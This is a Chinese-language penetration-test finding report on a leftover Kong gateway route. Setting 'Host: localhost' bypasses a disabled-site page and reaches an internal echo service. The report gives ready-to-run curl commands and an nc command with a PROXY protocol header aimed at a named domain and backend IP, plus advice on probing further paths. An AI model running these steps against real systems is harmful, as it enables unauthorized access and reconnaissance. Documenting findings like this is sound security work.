# Kong 遗留 catch-all 路由：Host 改 localhost（大小写敏感）即绕过 disabled 页直打 http-echo

来源：task#242 / finding_id=3281（confirmed，medium；vuln_class=unauthorized）
实例：https://track.duelbits.com（正常 Host → 403 `Location: /disabled.html`）
上游：173.234.67.7:8000（PROXY protocol v1），`X-App-Name: http-echo`、`X-App-Version: 1.0.0`

## 1. 原理
该 Kong 上残留一条 catch-all 路由，其 host 匹配写成了 `localhost`（或含该值）。请求的 Host 头一旦
**精确等于** `localhost`（大小写敏感），Kong 就会命中该路由并把请求转给 http-echo 上游，从而跳过
本该显示的 `/disabled.html` 停用页。这属于"网关配置遗留"而非漏洞利用——它把内部 echo 服务暴露成可探测身份。

## 2. 前置条件
- 目标为 Kong（响应头常有 `X-Kong-Request-Id`、`Server: kong/x.y`）。
- 正常访问返回 `403` + `Location: /disabled.html`（站点已被停用/下线）。
- 必须 `curl -sk --noproxy '*'` 直连（Kong 对 TLS/SNI 与代理链敏感）。

## 3. 三发定性
```bash
H='https://track.duelbits.com'

# ① 基线：正常 Host → 403 停用页
curl -sk --noproxy '*' -D - -o /dev/null "$H/" | head -8
# 期望：403 + Location: /disabled.html

# ② 主判据：Host 改 localhost → 200 且是 echo 服务
curl -sk --noproxy '*' -H 'Host: localhost' -D hdr.txt -o body.txt "$H/"
head -1 hdr.txt; grep -iE 'x-app-name|x-app-version|x-kong' hdr.txt; cat body.txt
# 实测：200 + X-App-Name: http-echo + X-App-Version: 1.0.0，body = "echo"

# ③ 上游健康端点（进一步确权）
curl -sk --noproxy '*' -H 'Host: localhost' "$H/health"
# 实测：{"status":"ok"}
```

## 4. 大小写敏感性矩阵（区分"真匹配"与"通配"）
| Host | 结果 |
|---|---|
| `localhost` | **200**（命中） |
| `Localhost` / `LOCALHOST` | 404（不命中） |
| `127.0.0.1` | 404（不命中） |
| 真实域名 | 403 `/disabled.html` |

⇒ 匹配是**精确字符串**，不是正则/通配 ⇒ 说明是配置里写死的遗留 host。

## 5. 直打上游（拿到 IP 后）
```bash
# Kong 回源链路用 PROXY protocol v1，裸打需先发 PROXY 头
printf 'PROXY TCP4 1.1.1.1 2.2.2.2 12345 8000\r\nGET /health HTTP/1.1\r\nHost: localhost\r\n\r\n' \
  | timeout 5 nc 173.234.67.7 8000
# 实测回：{"status":"ok","v":"rc_2026_11_12"}
```
注意：不带 PROXY 头直接 HTTP 通常无响应/乱码（上游只认 PROXY 行）——这是判"是否同一 upstream"的关键。

## 6. 判据汇总（三条）
1. 默认 Host = 真实域名 → 403 + `Location: /disabled.html`（站点确实被停用）；
2. `Host: localhost` → 200 且带 `X-App-Name: http-echo`（命中遗留路由）；
3. 大小写变体 404（精确匹配）+ `/health` 返回 `{"status":"ok"}`（上游是真实 echo 服务）。

## 7. 失败时的常见原因
| 现象 | 原因 / 处理 |
|---|---|
| `Host: localhost` 也 403 | 该 Kong 已清理该路由 → 本条不成立（记录 negative） |
| 404 | 大小写/多余空格/带了端口（试 `localhost:80`）；也可能是别的 Kong 版本行为 |
| 200 但是正常站点 | 打错了 vhost；确认是那个"已停用"的子域 |
| 502/503 | 路由命中但上游挂了 → 仍是"路由绕过"成立，只是目标不可用 |
| 000 / 空 | 没加 `--noproxy '*'` |
| 直打 IP 无响应 | 上游要 PROXY protocol v1 头；先发 `PROXY TCP4 ...` 行 |

## 8. 影响与边界（如实）
- 成立：绕过停用页访问 Kong 上游 echo 服务，拿到内部应用身份（`X-App-Name: http-echo`、版本）与运行版本戳
  （`/health` 回 `v=rc_2026_11_12`）⇒ 可判断环境/发布轮次，为后续探测提供锚点。
- 边界：echo 服务本身只回显，**不含业务数据**；未发现可用于读用户数据/写入的端点。
  升级条件：若该 catch-all 还能路由到真实业务服务（改 Path 逐个试），则危害大幅上升。